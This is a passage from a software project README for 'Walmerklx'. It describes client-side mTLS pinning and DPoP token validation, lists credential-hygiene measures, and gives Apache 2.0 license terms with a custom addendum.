   `WalmerklxClient` enhances the core security posture of `walmerklx_system` by enforcing strict client-side mTLS certificate pinning and ephemeral DPoP (Demonstrating Proof-of-Possession) token validation at the desktop application boundary. This guarantees that control plane credentials cannot be hijacked, spoofed, or replayed against the mesh sidecar.

---

## 12. Security & Credential Hygiene

- API credentials and private cryptographic keys are strictly excluded from version control tracking via `.gitignore`.
- In-flight communication is protected by mutual TLS (mTLS) with SPIFFE identity verification and DIFC capability tokens.
- All egress payloads are inspected by real-time DLP filters to prevent unintentional credential leakage.

---

## 13. License

Licensed under the **Apache License, Version 2.0** with the **Walmerklx Cybersecurity Addendum**. See [LICENSE](file:///o:/PROJECTS/Walmerklx/walmerklx_system/LICENSE) for complete licensing terms and usage conditions.
